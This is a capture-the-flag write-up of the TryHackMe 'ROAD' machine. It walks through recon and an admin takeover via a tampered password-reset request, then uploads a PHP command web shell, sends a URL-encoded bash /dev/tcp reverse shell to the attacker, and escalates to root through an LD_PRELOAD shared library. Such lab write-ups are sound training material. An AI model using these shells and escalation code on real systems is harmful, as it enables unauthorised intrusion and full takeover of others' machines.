# TryHackMe: ROAD Writeup
 
I started with a full port scan to see what the box was running:
 
```bash
nmap -p- --min-rate 1000 -T4 -Pn <IP>
```
 
Only two ports were open, SSH (22) and HTTP (80). I ran a service scan on them to get versions and default script output:
 
```bash
nmap -p 22,80 -sCV -Pn <IP>
```
 
Nothing useful came out of that, so the website on port 80 was the only real way in.
 
I fired up gobuster to look for hidden paths:
 
```bash
gobuster dir -u http://<IP> -w <WORDLIST> -x .php,.html,.js
```
 
It found `/v2`, which looked like an API. Visiting it redirected me to `/v2/admin/login.html`. There was a register button on that page, so I made an account at `/v2/admin/register.html`, logged in, and landed on the dashboard at `/v2/index.php`.
 
The dashboard let me change my profile picture, but the page said only `admin@sky.thm` could upload. The upload itself had no file type check, though. That meant I could upload whatever I wanted, which I'd come back to later.
 
The admin account was the goal, so I went looking for a way to take it over. The password reset page at `/v2/ResetUser.php` let me reset a user's password. The username field was locked in the form, so I reset my own account with Burp Suite running in the background. In the captured POST request, my username was sitting right there in the body. I changed it to `admin@sky.thm`, forwarded the request, and set a new password. Then I logged in as admin with that password, and it worked.
 
Going back to the profile upload, I read through the page source and found a comment that pointed to where uploads get saved: `/v2/profileimages`. Now I had a place to put a file and a way to run it.
 
I wrote a small PHP command shell and uploaded it as my profile image:
 
```php
<?php
if (isset($_REQUEST["cmd"])) {
    echo "<pre>";
    $cmd = $_REQUEST["cmd"];
    system($cmd);
    echo "</pre>";
    die;
}
?>
```
 
Before going further, I checked that it actually ran commands:
 
```bash
curl "http://<IP>/v2/profileimages/cmd.php?cmd=id"
```
 
It did. I opened a listener on my machine:
 
```bash
nc -lvnp <PORT>
```
 
Then I sent a bash reverse shell through the web shell. The payload is URL-encoded, which is why it looks messy. Decoded, it is `bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'`:
 
```bash
curl "http://<IP>/v2/profileimages/cmd.php/?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F<IP>%2F<PORT>%200%3E%261%27"
```
 
A shell came back to my listener. I confirmed who I was with `id`, then made it a proper interactive shell so tab completion and Ctrl+C would work:
 
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
 
I pressed `CTRL + Z` to background it, then ran this in my local terminal and brought it back to the foreground:
 
```bash
stty -echo raw; fg
```
 
Last, I set the terminal type inside the shell:
 
```bash
export TERM=xterm
```
 
With a usable shell, I started looking around the box. I checked the kernel version, any root cron jobs, SUID binaries, and listening ports:
 
```bash
uname -a
crontab -l
find / -user root -type f -perm /4000 2>/dev/null
ss -tulpn
```
 
Two ports stood out from the `ss` output: 3306, the default MySQL port, and 27017, the default MongoDB port. I tried MongoDB first:
 
```bash
mongo
show dbs
```
 
There were four databases: `admin`, `backup`, `config`, and `local`. `backup` looked like the one with something in it. The `user` collection had what I needed:
 
```bash
use backup
show collections
db.user.find()
```
 
It had the credentials for a `webdeveloper` account. I tried them over SSH, and they worked:
 
```bash
ssh webdeveloper@<IP>
```
 
I grabbed the user flag from the home directory and started on privilege escalation. The first thing I always check is `sudo -l`:
 
```bash
sudo -l
```
 
Two things jumped out. First, `env_keep+=LD_PRELOAD` was set, meaning `sudo` keeps the `LD_PRELOAD` variable when it runs a command. Second, `webdeveloper` could run `/usr/bin/sky_backup_utility` as root. Put those together and the path is clear: if I can get my own shared library loaded before that binary runs, the library's code runs as root.
 
I wrote the library in `/tmp`. The `_init` function runs as soon as the library loads, so it clears `LD_PRELOAD`, sets the UID and GID to 0, and spawns a root bash:
 
```c
/* /tmp/shell.c */
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
 
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash -p");
}
```
 
I compiled it as a shared object:
 
```bash
gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
```
 
Then I ran the allowed binary with the library preloaded:
 
```bash
sudo LD_PRELOAD=/tmp/shell.so /usr/bin/sky_backup_utility
```
 
I was root. The last thing was the root flag:
 
```bash
cat /root/root.txt
```
